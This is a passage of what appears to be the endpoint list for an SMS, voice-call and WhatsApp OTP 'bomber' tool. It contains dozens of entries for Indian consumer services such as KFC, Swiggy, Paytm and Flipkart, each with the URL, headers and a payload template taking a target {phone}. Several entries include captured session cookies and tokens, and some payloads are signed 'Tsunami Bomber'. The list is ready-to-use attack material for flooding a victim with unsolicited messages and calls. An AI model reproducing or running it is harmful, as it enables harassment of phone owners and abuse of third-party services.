        "firstName": ""
      },
      "phone_format": "raw"
    },
    {
      "name": "PizzaHut",
      "method": "POST",
      "url": "https://api.pizzahut.io/v1/otp/generate",
      "headers": {
        "Host": "api.pizzahut.io",
        "content-length": "25",
        "x-trace-id": "f222f460-946d-4c59-bb9e-e87db924399c",
        "x-environment-flag": "production",
        "user-agent": "Mozilla/5.0 (Linux; Android 8.1.0; CPH1909) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.127 Mobile Safari/537.36",
        "recaptcha-token": "03AGdBq25_PaOvx0wAkF3F42ZlMFOK_MV_jF_Q02EKNfJN8lM1f5HSf9d4yxlWDX0Le16IU8rhHV_IUx_CkclsYMviCYTWbvdiiiaUjzTCt52xgED29gx9PW5i0enDH01ne5h3-7hE5d1XFUDaNz33HvJHsupCC1fkOXCHRmkVDOIrKrP-ucgZk8QOOtAgIfe8PJ5JkPH1eLdKVyJb5Sd3lYd8zPZUim1pt59CqOeuK_YD4PQVMt1vBoazROTGEFBfqapC40sBHBK-EbG3CjOCc3y9f7jVinXG8MZ8nhEbfUwqE4b5bGVaV3UAe3isB441XwKqYxVibHbPQwY90oq5O5o1aGB2i6aN7AUo2o5zUYA1uRIVdFZuKlZ7G2k4QusN9seS6HqHv3xESCH-C8Zk3L9QOYiO6pczr9YnkKPX8jl1lt2z4YiTRuyz1oVCFFD8qd8YFj2LMPKqgLNr8DGBPpbLtQhwArKtzQ",
        "content-type": "application/json; charset=utf-8",
        "accept": "/",
        "origin": "https://www.pizzahut.co.in",
        "sec-fetch-site": "cross-site",
        "sec-fetch-mode": "cors",
        "sec-fetch-dest": "empty",
        "accept-encoding": "gzip, deflate, br",
        "accept-language": "en-US,en;q=0.9,hi;q=0.8"
      },
      "data": {
        "phone": "+91{phone}"
      },
      "phone_format": "with_plus91"
    },
    {
      "name": "KFC",
      "method": "POST",
      "url": "https://online.kfc.co.in/OTP/ResendOTPToPhoneForLogin?ts=1604560285228",
      "headers": {
        "Host": "online.kfc.co.in",
        "content-length": "65",
        "accept": "application/json, text/plain, /",
        "__requestverificationtoken": "x4nkEUgK8ry30gyy-VfQiKwfxseHkYTZKSPIpJHHlL-XhI5qidMgytvqfMZQsnrTBUVN3nwjxfkI70h7NsrayLrZYPH3voJRiGqlvga3w4U1:gCgZsKH5NNJvB6KvrR3oFpE5mADmB1LbVgWsjUpzeWB9ciFioAJphnNwbb4J_wlGLz1-gFLxPsXqOC6EdFC0aUgBW3Yw6JgX0E4zxTsvHK81",
        "user-agent": "Mozilla/5.0 (Linux; Android 8.1.0; CPH1909) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.127 Mobile Safari/537.36",
        "content-type": "application/json;charset=UTF-8",
        "origin": "https://online.kfc.co.in",
        "sec-fetch-site": "same-origin",
        "sec-fetch-mode": "cors",
        "sec-fetch-dest": "empty",
        "referer": "https://online.kfc.co.in/login",
        "accept-encoding": "gzip, deflate, br",
        "accept-language": "en-US,en;q=0.9,hi;q=0.8",
        "cookie": "AWSALBCORS=MeqABDSeOyrESZIiOztr+/dF2jLY1lkvK/lkcXOvFnhiQE175smiXPicimckBVoNVVsLYORg6pCeywKiRTWMEBWbvx6yuaue6opXNERoCV1DWLQY36Eeg8SArhQp; AWSALB=MeqABDSeOyrESZIiOztr+/dF2jLY1lkvK/lkcXOvFnhiQE175smiXPicimckBVoNVVsLYORg6pCeywKiRTWMEBWbvx6yuaue6opXNERoCV1DWLQY36Eeg8SArhQp; bm_sv=53C041FCCE2D6FD3321A79351020FAEE~j7cP9L6VSQPYRsbqLGwt8RzkCA7V09u+MYoqGjWndCnTL4j208Z54azeQUSPERX7dHmnfetoe8Blit8FcvWB+lLO0Gio3JdGnOK81vxniNzaz/6Czf75vPN75p3DpRRdLJZVk7M3y6fx6tdmSpXyoBG7KiNxW+q5BbuJE3qcazw=; _uetvid=13d96d501f3611eb9d18c9a8fb16b76e; _uetsid=13d701c01f3611eb9030050f6efd80a0; cto_bundle=v6U7KV9RV1NKVWtoSEtBdDMya1dZTlc4b2M2dzQzM0MlMkZ1T2VoRnhDWEh1eDJ1N0k1OERVQ2lldWhsbFBMckpQeGRNdUZURmdZM0FDa3VmckJnaXdKOUJpOEpWSzQlMkZuMldDMVJkNVpnWXJmUmt1dkZSYW1wSXRvWUkzVjY5RHZXVyUyRkFGVVNJJTJGRUtZNzglMkI5NXBvcFBpOFppVmNnJTNEJTNE; _gat_UA-39424837-1=1; _fbp=fb.2.1604560269277.677327095; _gid=GA1.3.377892622.1604560269; _ga=GA1.3.414417970.1604560269; _gcl_au=1.1.1092294754.1604560267; ak_bmsc=860EE33AEA9A8D4CE7CD119FB1EC9729173A5D44517B000088A5A35F5D2C630E~plrfzJjarBUPpvI/sB4VDBhfhmuvZmyIdTSmfJO51YDwdxrYhO0dYKeemjEYuml7EVEmBBdQHQH6HS9LQu4ykNnTUlBRrT6uVYBR7TpoT6tdxQeizvLILFLVbF5pTz7NTBq5WZOF6g9erOVAkhbUIbwYYz4iCzqJCl2Wo1ylX8ymzBU6aGw/kZg4pdvpcnJUSSukS06r35CrtmMWdb97+iPdRAdyMWIEJbjdgxbSjv4d+TygRxNTcW6i2u4YdYMh2K0ecaobDsPHqhZw8158pNpw==; bm_mi=10E2246CA83B5612391BF358428BA8FF~a4AjJ6XvWPiCIqFnU4fyEM78uMiZ4SlzvPaSmlVSrOb+W72E6X9ohJm7wc2y1PLh74Iy2fUNtO+abymSudnyymsw19y9ObFoESGl0lqkXYd9MV3Ee1GWTgw0PtiiEsNTA3PF5Kn6Ch7sQWs+8uE+cToMSn2/QGSD6uT134pquP2Dz08bhPW3MgdTwFfp6+hkHftBKJFUSshzbqRDgERqde8PyHPHj4Njzgor9fND94EQrXchiz1L1ySYsHiSaaDf/qCLVJF0yXYg9Z33xk/ifAQ7cFDtvj2jCDnueLCplvM=; KFCI.A.SID_o=low4l2ltqydlp2mwtosdmg5k; KFCI.A.SID=low4l2ltqydlp2mwtosdmg5k; KFCI.IMS=False; KFCI.LC=en-US; KFCI.ReMe=False; KFCI.CHNL=All; KFCI.IPO=False; KFCI.ASD=False; KFCI.OM=None"
      },
      "data": {
        "phoneNumber": "{phone}",
        "AuthorizedFor": "3",
        "Resend": "false"
      },
      "phone_format": "raw"
    },
    {
      "name": "BurgerKing",
      "method": "POST",
      "url": "https://consumer-apis.burgerking.in/api/v1/user/signUp",
      "headers": {
        "Host": "consumer-apis.burgerking.in",
        "content-length": "23",
        "appversion": "1.6",
        "authorization": "eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJpZGVudGl0eSI6IlRFTVA2OTIyMjg1MjcxNjA0NTYxMTc2IiwiZXhwIjoxNjA0NTYxMjM2fQ.GU9L_HlIAZEQqfxi2nK0o2VGW8Y1L1JS8giVDn85F70",
        "content-type": "application/json",
        "access-control-allow-origin": "",
        "accept": "application/json, text/plain, */",
        "timestamp": "1604561218463",
        "userid": "TEMP6922285271604561176",
        "user-agent": "Mozilla/5.0 (Linux; Android 8.1.0; CPH1909) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.127 Mobile Safari/537.36",
        "platform": "web",
        "type": "dinein",
        "encryptionkey": "39c9c62a58dc93a3787b7dc7727b289b7583b678d44fc2c17e2887150a11db38",
        "origin": "https://www.burgerking.in",
        "sec-fetch-site": "same-site",
        "sec-fetch-mode": "cors",
        "sec-fetch-dest": "empty",
        "referer": "https://www.burgerking.in/",
        "accept-encoding": "gzip, deflate, br",
        "accept-language": "en-US,en;q=0.9,hi;q=0.8"
      },
      "data": {
        "phone_no": "{phone}"
      },
      "phone_format": "raw"
    },
    {
      "name": "Dineout",
      "method": "POST",
      "url": "https://www.dineout.co.in/xhrajaxrequest/user_signup",
      "headers": {
        "Host": "www.dineout.co.in",
        "content-length": "65",
        "accept": "application/json, text/javascript, /; q=0.01",
        "x-requested-with": "XMLHttpRequest",
        "user-agent": "Mozilla/5.0 (Linux; Android 8.1.0; CPH1909) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.127 Mobile Safari/537.36",
        "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
        "origin": "https://www.dineout.co.in",
        "sec-fetch-site": "same-origin",
        "sec-fetch-mode": "cors",
        "sec-fetch-dest": "empty",
        "referer": "https://www.dineout.co.in/non-veg-special-restaurants-near-me",
        "accept-encoding": "gzip, deflate, br",
        "accept-language": "en-US,en;q=0.9,hi;q=0.8",
        "cookie": "pwa=0; WZRK_S_48K-44K-5R5Z=%7B%22p%22%3A1%2C%22s%22%3A1604561879%2C%22t%22%3A1604561879%7D; WZRK_G=c0a4edbd231e4af5975c7c0013b03754; gaClientId=403939189.1604561878; _gat=1; G_ENABLED_IDPS=google; _fbp=fb.2.1604561878472.1759911387; _col_uuid=23b8f026-f1d4-42ee-9431-9ddae2926e46-62no; _gid=GA1.3.529280843.1604561878; _ga=GA1.3.403939189.1604561878; firstUser=2; connect.sid=s%3ANQCFBDI97YYDwUIsGGIxhtr2ROMdpU9R.wov1d5tZLKCYTQMvAeauuc9FMD6qiPP4qXZPvZHjXj8; city_id=0; city_name=Delhi; firstVisit=1; countly_webapp_uid=NQCFBDI97YYDwUIsGGIxhtr2ROMdpU9R"
      },
      "data": {
        "_raw": "name=Tsunami+Bomber&email=tsunami%40gmail.com&phone={phone}"
      },
      "phone_format": "raw"
    },
    {
      "name": "Oyo_2",
      "method": "POST",
      "url": "https://www.oyorooms.com/api/pwa/generateotp?locale=en",
      "headers": {
        "Host": "www.oyorooms.com",
        "content-length": "51",
        "xsrf-token": "boLn36fK-mo1gdL-u8ajd3_1ihYopPCtdUXk",
        "user-agent": "Mozilla/5.0 (Linux; Android 8.1.0; CPH1909) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.127 Mobile Safari/537.36",
        "content-type": "text/plain;charset=UTF-8",
        "accept": "/",
        "origin": "https://www.oyorooms.com",
        "sec-fetch-site": "same-origin",
        "sec-fetch-mode": "cors",
        "sec-fetch-dest": "empty",
        "referer": "https://www.oyorooms.com/login",
        "accept-encoding": "gzip, deflate, br",
        "accept-language": "en-US,en;q=0.9,hi;q=0.8",
        "cookie": "bm_sv=51FB5B26188E3B1A010377CA066F396A~CdOf94m28FvrgJlHsOMLxibMoTRC6EFtC5/w4xrbhmR4D0PcjfY9g2ihtdKEB4OHQqnE2Jjbp7KppArQqMLTuh+CeqTXDufQJWSEKy1TuQT4rsT/uvtN+faeGA8IknJCYpnCGnu6xc7xWjjXStxNJ5so+CPy/9VEGNXKBijJ73A=; cto_bundle=dW5EdV9uQVJFR0l6ck03aGJiODZUNEJaNnlvSTZnSWZyN2Z5UTIyYnVMOERvMGhVRjBLVnR1TGE2TzRPczZEYXpsJTJGTkVQeFFHV0F5Z3B0anA3WXhGV0U0d1BObVdFOWZZZmxtJTJGYjJUSTZ6VnBzSUpneGp1cmJXQk1GclUlMkZPWHY0SUlrNFhmVWVpUU5DM0RpaCUyQmVWRG8lMkJURHRnJTNEJTNE; isHomepageViewed=true; XSRF-TOKEN=boLn36fK-mo1gdL-u8ajd3_1ihYopPCtdUXk; expd=mww2%3A1%7CBnTc%3A0%7Cnear%3A0%7Cioab%3A0%7Cmhdp%3A1%7Cbcrp%3A1%7Cpwbs%3A1%7Cmwsb%3A0%7Cslin%3A1%7Chsdm%3A2%7Clpex%3A1%7Clphv%3A0%7Cdpcv%3A0%7Cgmab%3A0%7Curhe%3A0%7Cprdp%3A1%7Ccomp%3A1%7Csldw%3A1%7Cmdab%3A0%7Cnrmp%3A1%7Cnhyw%3A1%7Cwboi%3A1%7Csst%3A1%7Ctxwb%3A1%7Cpod2%3A1%7Clnhd%3A1%7Cppsi%3A0%7Cgcer%3A1%7Crecs%3A1%7Cswhp%3A0%7Clvhm%3A0%7Cgmbr%3A0%7Cyolo%3A0%7Crcta%3A0; moe_uuid=d9b15c19-958d-4838-a4d8-0e6313f6a899; _gat=1; _gid=GA1.2.699494446.1604562049; _ga=GA1.2.amp-tFq7fxKPkXNa-cpIDmePQBTOwAeIzBBnke122oC9lel3Qtmxqes1NIPJmeZgfdPf; AMP_TOKEN=AHTRwNPhj7EtxJyD_RuBPs0ZuKIjp3o66t2xkKdQ5e3etnndiGTnnnnQ_AubASePzWJrB0U9UG1kI8wAwUavSq4w; ak_bmsc=0C93250BD2DE35694F06122DB2E120D2173A5D9DAD03000075ACA35FE266D14F~plySTVe+pT2eOrbJN47u/7i+QwcW0RcnGWTJz6IJ0GQQVUl1MO9HBlgBFSOEw7ao237yJL+waqU3yDA7Jm+KjV4ekkL8Dt2uiMmfcnOp5EIdpmDl6M0mh2hknzbcuwESX4baJYGwNMQknsOdvsW9gm8t3gyXg1dUHALioONwH94dicpzxiMVpJOeFXIeodlgSmz1W5PZMOXVsESZMqDQG1oWejFGAWxv15uNJ7XGBOHpHHfMu+AP7s++/owSlZgpvOec+17LzcnFiONwLWS53X1Q==; bm_mi=572BF703EB3A8A3CCE6E5FD82C29C478~51QSzfNmDn5IBhYqDJrzVU3WLdDQOteJiUPFoVQzy6NZNTnU1F7cPWvTpHcAkbvjhkg3RolB8h/HSpaiGGjWv70EjySjqm29iAcceWKMAHFnNKIDOwquTXIkWJaGRnVARK4t/XWBuPOctTVN8zyBpYjQFaN43JKN0ZPtxlAIUJWn16nQxpCePxcya77BAObWGX0fNvVpVhhL+YFu921bU4HaJeMF2XXwditZEPfZk1/d1g9XNrcgT42oEcIxATz1SY3VB8wGazeROpsY0sd8gR3gl4IJZmOMK4sy0L+3rfM=; ql=false; _uid=Not%20logged%20in; _csrf=m7_2j5oJ99S-vPQepeMS7NuS; X-Location=georegion%3D104%2Ccountry_code%3DIN%2Cregion_code%3DUP%2Ccity%3DNOIDA%2Clat%3D28.57%2Clong%3D77.32%2Ctimezone%3DGMT%2B5.50%2Ccontinent%3DAS%2Cthroughput%3Dlow%2Cbw%3D1%2Casnum%3D45609%2Cnetwork_type%3Dmobile%2Clocation_id%3D0; acc=IN; connect.sid=s%3AyIOWYcRpe2dpqYe6TkC2AP5LpxUGjTuO.tGRFa%2B%2BrE%2F5l51ClfuEVJ6kPoE4KoCaIUFvzRzVHZ7c; _fbp=fb.1.1603884913496.917081192; tvc_utm_content=(not set); tvc_utm_key=(not set); tvc_utm_campaign=(not set); tvc_utm_medium=organic; tvc_utm_source=google; _gcl_au=1.1.933447383.1603884913; fingerprint2=d4f670396357a34731ad7e9b3ea2be0c; token=SFI4TER1WVRTakRUenYtalpLb0w6VnhrNGVLUVlBTE5TcUFVZFpBSnc%3D; appData=%7B%22userData%22%3A%7B%22isLoggedIn%22%3Afalse%7D%7D; mab=2e11992dc4c54dd59fe36360f6447c97"
      },
      "data": {
        "phone": "{phone}",
        "country_code": "+91",
        "nod": 4
      },
      "phone_format": "raw"
    },
    {
      "name": "Purplle",
      "method": "GET",
      "url": "https://www.purplle.com/api/account/authorization/send_otp?phone={phone}&action=register",
      "headers": {
        "Host": "www.purplle.com",
        "device_id": "TEC3cjyVJhEFPGsSHw",
        "tracestate": "2174843@nr=0-1-2174843-954632846-ab28153acde8ef8e----1604563013484",
        "traceparent": "00-9c150aeaf03c0d35987fe67bd2403510-ab28153acde8ef8e-01",
        "user-agent": "Mozilla/5.0 (Linux; Android 8.1.0; CPH1909) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.127 Mobile Safari/537.36",
        "newrelic": "eyJ2IjpbMCwxXSwiZCI6eyJ0eSI6IkJyb3dzZXIiLCJhYyI6IjIxNzQ4NDMiLCJhcCI6Ijk1NDYzMjg0NiIsImlkIjoiYWIyODE1M2FjZGU4ZWY4ZSIsInRyIjoiOWMxNTBhZWFmMDNjMGQzNTk4N2ZlNjdiZDI0MDM1MTAiLCJ0aSI6MTYwNDU2MzAxMzQ4NH19",
        "content-type": "application/x-www-form-urlencoded",
        "accept": "application/json, text/plain, /",
        "token": "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJkZXZpY2VfaWQiOiJURUMzY2p5VkpoRUZQR3NTSHciLCJtb2RlX2RldmljZSI6Im1vYmlsZSIsIm1vZGVfZGV2aWNlX3R5cGUiOiJ3ZWIiLCJpYXQiOjE2MDQ1NjI5NDksImV4cCI6MTYxMjMzODk0OSwiYXVkIjoid2ViIiwiaXNzIjoidG9rZW5taWNyb3NlcnZpY2UifQ.EkypF1yZUZ0273bPGpFrC7ARa-Nv3xfjWLcAWwypWNs",
        "sec-fetch-site": "same-origin",
        "sec-fetch-mode": "cors",
        "sec-fetch-dest": "empty",
        "referer": "https://www.purplle.com/login",
        "accept-encoding": "gzip, deflate, br",
        "accept-language": "en-US,en;q=0.9,hi;q=0.8",
        "cookie": "sessionExpiryTime=1604564806; _cfruid=20a4bcebdd179c4e63fbbeb0d6271eef3e5ec651-1604563004; cf_bm=9b13a29b50f7e10544e41f92eb7dd146692e3d7e-1604563004-1800-AW3mGq8peEPN0yAegFSPA95oysBWcvWDsh8ey4YhGG03hJHlYCNKYfyIAEfNhKm5b9SwcQd6bgGY1aSlO18xR1Y=; _fbp=fb.1.1604562970512.1162148084; _gat_UA-28132362-1=1; _gcl_marco=1.1981215102.1604562967; _gid=GA1.2.990407877.1604562967; _ga=GA1.2.279546588.1604562967; _gcl_au=1.1.1568865454.1604562965; g_state={\"i_p\":1604570161363,\"i_l\":1}; cto_bundle=WnK_wl9wUEtvUHhZcDc2UFFvVXpKdGNhUW9pR1g5M01YZ3VSJTJCYk1wUkJvUXJ5eEolMkZrTEVqWDRQOVZ2TWhLSXpQcEl3cnlYS09tZHM5UUxCSDdsUThBY2x3UTdBS29iR29odnJSUnFUTUQ1ZGVQa3hxdFhmNFpLZyUyRmdTaXYlMkZObzB3bVpNTnBPWENTQ0E5JTJGRkZocnBLTHBnYWt3JTNEJTNE; isSessionDetails=true; session_id=e01c026cfe88113e8f8903e0a42f0a3b; sessionCreatedTime=1604562951; environment=prod; client_ip=2401%3A4900%3A45dc%3A3edf%3A9d7d%3A63b9%3A43d%3A5e4a; session_initiated=Direct; _tmpsess=TEC3cjyVJhEFPGsSHw_1604562950; token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJkZXZpY2VfaWQiOiJURUMzY2p5VkpoRUZQR3NTSHciLCJtb2RlX2RldmljZSI6Im1vYmlsZSIsIm1vZGVfZGV2aWNlX3R5cGUiOiJ3ZWIiLCJpYXQiOjE2MDQ1NjI5NDksImV4cCI6MTYxMjMzODk0OSwiYXVkIjoid2ViIiwiaXNzIjoidG9rZW5taWNyb3NlcnZpY2UifQ.EkypF1yZUZ0273bPGpFrC7ARa-Nv3xfjWLcAWwypWNs; visitorppl=TEC3cjyVJhEFPGsSHw; mode_device=mobile; _cfduid=d9295b4e312bb8c952cfa125eeae5ea1b1604562949"
      },
      "phone_format": "raw"
    },
    {
      "name": "AngelBroking",
      "method": "POST",
      "url": "https://www.angelbroking.com/form-gateways/oda-form.php",
      "headers": {
        "Host": "www.angelbroking.com",
        "content-length": "123",
        "cache-control": "max-age=0",
        "upgrade-insecure-requests": "1",
        "origin": "https://www.angelbroking.com",
        "content-type": "application/x-www-form-urlencoded",
        "user-agent": "Mozilla/5.0 (Linux; Android 8.1.0; CPH1909) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.127 Mobile Safari/537.36",
        "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,/;q=0.8,application/signed-exchange;v=b3;q=0.9",
        "sec-fetch-site": "same-origin",
        "sec-fetch-mode": "navigate",
        "sec-fetch-user": "?1",
        "sec-fetch-dest": "document",
        "referer": "https://www.angelbroking.com/open-demat-account",
        "accept-encoding": "gzip, deflate, br",
        "accept-language": "en-US,en;q=0.9,hi;q=0.8",
        "cookie": "umqSiteTimer=0; 19229.vst=%7B%22s%22%3A%2226f30b91-0d2c-422e-b023-dd8565155821%22%2C%22t%22%3A%22returning%22%2C%22lu%22%3A1604564031935%2C%22lv%22%3A1604563645897%2C%22lp%22%3A0%7D; cto_bundle=WkNuxl9vZThZc2d1RFZEVHFTYnlLUE1QYTNQMWR0YlFmVTZ3RVN4emN4OGluUkpYOTMlMkY4ZHRVTVJWOGFpQkluJTJCdW5BVnJFUnVNU2x2aEk4ckxOWW1DaDN6SmpucWJGZTl0OWFlb0VoOWlCRnVxeUlnSExpMnMyUThyVzlGekFsRkJBU1M5UkN6SkxJbFlFbzJWT3BjRGIlMkJxRlElM0QlM0Q; gat_UA-1186489-17=1; umqorderVal2=%229519874704%22; storejs=%22storejs%22; PageCookie=Lead:https://www.angelbroking.com/open-demat-account,Previous:https://www.angelbroking.com/; lotl=https%3A%2F%2Fwww.angelbroking.com%2F; _lo_v=1; _lorid=156545-1604563454540-8a19f094f5338582; _lo_uid=156545-1604563454540-7e143755be6613e0; LandPageCookie=https://www.angelbroking.com/; SourceMediumCookie30=direct/none; CookieSourceMedium=direct/none; _fbp=fb.1.1604563209374.2038457169; _gid=GA1.2.113287213.1604563179; _ga=GA1.2.amp-9OAU3zf-Ro1-GQscZ6fKiA; _gcl_au=1.1.229780243.1604563178; _cfduid=de733792a27631a027bfa486e16f221d41604563134"
      },
      "data": {
        "_raw": "name=Tsunami+Bomber&mobile={phone}&city=pune&web_placement_id=21&ref_url=-&page_url=%2Fopen-demat-account%2F&post-id=2752"
      },
      "phone_format": "raw"
    },
    {
      "name": "ASVM_Faizabad",
      "method": "POST",
      "url": "http://asvmfaizabad.org/register.php",
      "headers": {
        "Host": "asvmfaizabad.org",
        "Connection": "keep-alive",
        "Content-Length": "83",
        "Cache-Control": "max-age=0",
        "Upgrade-Insecure-Requests": "1",
        "Origin": "http://asvmfaizabad.org",
        "Content-Type": "application/x-www-form-urlencoded",
        "User-Agent": "Mozilla/5.0 (Linux; Android 8.1.0; CPH1909) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/85.0.4183.127 Mobile Safari/537.36",
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,/;q=0.8,application/signed-exchange;v=b3;q=0.9",
        "Referer": "http://asvmfaizabad.org/register.php",
        "Accept-Encoding": "gzip, deflate",
        "Accept-Language": "en-US,en;q=0.9,hi;q=0.8",
        "Cookie": "wh-widget-cookie=1"
      },
      "data": {
        "_raw": "id=6778500660&name=TsunamiBomber&mobile={phone}&email=hacker%40gmail.com&address=faizabad&pin=224001&submit=Register"
      },
      "phone_format": "raw"
    },
    {
      "name": "Tata Capital Voice Call",
      "url": "https://mobapp.tatacapital.com/DLPDelegator/authentication/mobile/v0.1/sendOtpOnVoice",
      "method": "POST",
      "headers": {"Content-Type": "application/json"},
      "data": lambda phone: f'{{"phone":"{phone}","isOtpViaCallAtLogin":"true"}}',
      "phone_format": "raw"
    },
    {
      "name": "1MG Voice Call",
      "url": "https://www.1mg.com/auth_api/v6/create_token",
      "method": "POST",
      "headers": {"Content-Type": "application/json; charset=utf-8"},
      "data": lambda phone: f'{{"number":"{phone}","otp_on_call":true}}',
      "phone_format": "raw"
    },
    {
      "name": "Swiggy Voice OTP",
      "url": "https://profile.swiggy.com/api/v3/app/request_call_verification",
      "method": "POST",
      "headers": {"Content-Type": "application/json"},
      "data": lambda phone: f'{{"mobile":"{phone}"}}',
      "phone_format": "raw"
    },
    {
      "name": "Flipkart Voice Call",
      "url": "https://www.flipkart.com/api/6/user/voice-otp/generate",
      "method": "POST",
      "headers": {"Content-Type": "application/json"},
      "data": lambda phone: f'{{"mobile":"{phone}"}}',
      "phone_format": "raw"
    },
    {
      "name": "Amazon Voice Call",
      "url": "https://www.amazon.in/ap/signin",
      "method": "POST",
      "headers": {"Content-Type": "application/x-www-form-urlencoded"},
      "data": lambda phone: f"phone={phone}&action=voice_otp",
      "phone_format": "raw"
    },
    {
      "name": "Paytm Voice Call",
      "url": "https://accounts.paytm.com/signin/voice-otp",
      "method": "POST",
      "headers": {"Content-Type": "application/json"},
      "data": lambda phone: f'{{"phone":"{phone}"}}',
      "phone_format": "raw"
    },
    {
      "name": "Zomato Voice Call",
      "url": "https://www.zomato.com/php/o2_api_handler.php",
      "method": "POST",
      "headers": {"Content-Type": "application/x-www-form-urlencoded"},
      "data": lambda phone: f"phone={phone}&type=voice",
      "phone_format": "raw"
    },
    {
      "name": "MakeMyTrip Voice Call",
      "url": "https://www.makemytrip.com/api/4/voice-otp/generate",
      "method": "POST",
      "headers": {"Content-Type": "application/json"},
      "data": lambda phone: f'{{"phone":"{phone}"}}',
      "phone_format": "raw"
    },
    {
      "name": "Ola Voice Call",
      "url": "https://api.olacabs.com/v1/voice-otp",
      "method": "POST",
      "headers": {"Content-Type": "application/json"},
      "data": lambda phone: f'{{"phone":"{phone}"}}',
      "phone_format": "raw"
    },
    {
      "name": "Uber Voice Call",
      "url": "https://auth.uber.com/v2/voice-otp",
      "method": "POST",
      "headers": {"Content-Type": "application/json"},
      "data": lambda phone: f'{{"phone":"+91{phone}"}}',
      "phone_format": "raw"
    },
    {
      "name": "KPN WhatsApp",
      "url": "https://api.kpnfresh.com/s/authn/api/v1/otp-generate?channel=AND&version=3.2.6",
      "method": "POST",
      "headers": {"x-app-id": "66ef3594-1e51-4e15-87c5-05fc8208a20f", "content-type": "application/json; charset=UTF-8"},
      "data": lambda phone: f'{{"notification_channel":"WHATSAPP","phone_number":{{"country_code":"+91","number":"{phone}"}}}}',
      "phone_format": "raw"
    },
    {
      "name": "Foxy WhatsApp",
      "url": "https://www.foxy.in/api/v2/users/send_otp",
      "method": "POST",
      "headers": {"Content-Type": "application/json"},
      "data": lambda phone: f'{{"user":{{"phone_number":"+91{phone}"}},"via":"whatsapp"}}',
      "phone_format": "raw"
    },
    {
      "name": "Jockey WhatsApp",
      "url": lambda phone: f"https://www.jockey.in/apps/jotp/api/login/resend-otp/+91{phone}?whatsapp=true",
      "method": "GET",
      "headers": {},
      "data": None,
      "phone_format": "raw"
    },
    {
      "name": "Rappi WhatsApp",
      "url": "https://services.mxgrability.rappi.com/api/rappi-authentication/login/whatsapp/create",
      "method": "POST",
      "headers": {"Content-Type": "application/json; charset=utf-8"},
      "data": lambda phone: f'{{"country_code":"+91","phone":"{phone}"}}',
      "phone_format": "raw"
    },
    {
      "name": "Lenskart SMS",
      "url": "https://api-gateway.juno.lenskart.com/v3/customers/sendOtp",
      "method": "POST",
      "headers": {"Content-Type": "application/json"},
      "data": lambda phone: f'{{"phoneCode":"+91","telephone":"{phone}"}}',
      "phone_format": "raw"
    },
    {
      "name": "NoBroker SMS",
      "url": "https://www.nobroker.in/api/v3/account/otp/send",
      "method": "POST",
      "headers": {"Content-Type": "application/x-www-form-urlencoded"},
      "data": lambda phone: f"phone={phone}&countryCode=IN",
      "phone_format": "raw"
    },
    {
      "name": "PharmEasy SMS",
      "url": "https://pharmeasy.in/api/v2/auth/send-otp",
      "method": "POST",
      "headers": {"Content-Type": "application/json"},
      "data": lambda phone: f'{{"phone":"{phone}"}}',
      "phone_format": "raw"
    },
    {
      "name": "Wakefit SMS",
      "url": "https://api.wakefit.co/api/consumer-sms-otp/",
      "method": "POST",
      "headers": {"Content-Type": "application/json"},
      "data": lambda phone: f'{{"mobile":"{phone}"}}',
      "phone_format": "raw"
    },
    {
      "name": "Hungama OTP",
      "url": "https://communication.api.hungama.com/v1/communication/otp",
      "method": "POST",
      "headers": {"Content-Type": "application/json"},
      "data": lambda phone: f'{{"mobileNo":"{phone}","countryCode":"+91","appCode":"un","messageId":"1","device":"web"}}',
      "phone_format": "raw"
    },
    {
      "name": "Meru Cab",
      "url": "https://merucabapp.com/api/otp/generate",
      "method": "POST",
      "headers": {"Content-Type": "application/x-www-form-urlencoded"},
      "data": lambda phone: f"mobile_number={phone}",
      "phone_format": "raw"
    },
    {
      "name": "Snapmint",
      "url": "https://api.snapmint.com/v1/public/sign_up",
      "method": "POST",
      "headers": {"Content-Type": "application/json"},
      "data": lambda phone: f'{{"phone":"{phone}"}}',
      "phone_format": "raw"
    },
    {
      "name": "Housing.com",
      "url": "https://login.housing.com/api/v2/send-otp",
      "method": "POST",
      "headers": {"Content-Type": "application/json"},
      "data": lambda phone: f'{{"phone":"{phone}","country_url_name":"in"}}',
      "phone_format": "raw"
    },
    {
      "name": "Khatabook",
      "url": "https://api.khatabook.com/v1/auth/request-otp",
      "method": "POST",
      "headers": {"Content-Type": "application/json"},
      "data": lambda phone: f'{{"phone":"{phone}","app_signature":"wk+avHrHZf2"}}',
      "phone_format": "raw"
    },
    {
      "name": "Netmeds",
      "url": "https://apiv2.netmeds.com/mst/rest/v1/id/details/",
      "method": "POST",
      "headers": {"Content-Type": "application/json"},
      "data": lambda phone: f'{{"mobile":"{phone}"}}',
      "phone_format": "raw"
    },
    {
      "name": "Nykaa",
      "url": "https://www.nykaa.com/app-api/index.php/customer/send_otp",
      "method": "POST",
      "headers": {"Content-Type": "application/x-www-form-urlencoded"},
      "data": lambda phone: f"source=sms&app_version=3.0.9&mobile_number={phone}&platform=ANDROID&domain=nykaa",
      "phone_format": "raw"
    },
    {
      "name": "RummyCircle",
      "url": "https://www.rummycircle.com/api/fl/auth/v3/getOtp",
      "method": "POST",
      "headers": {"Content-Type": "application/json"},
      "data": lambda phone: f'{{"mobile":"{phone}","isPlaycircle":false}}',
      "phone_format": "raw"
    },
    {
      "name": "Animall",
      "url": "https://animall.in/zap/auth/login",
      "method": "POST",
      "headers": {"Content-Type": "application/json"},
      "data": lambda phone: f'{{"phone":"{phone}","signupPlatform":"NATIVE_ANDROID"}}',
      "phone_format": "raw"
    },
    {
      "name": "Cosmofeed",
      "url": "https://prod.api.cosmofeed.com/api/user/authenticate",
      "method": "POST",
      "headers": {"Content-Type": "application/json"},
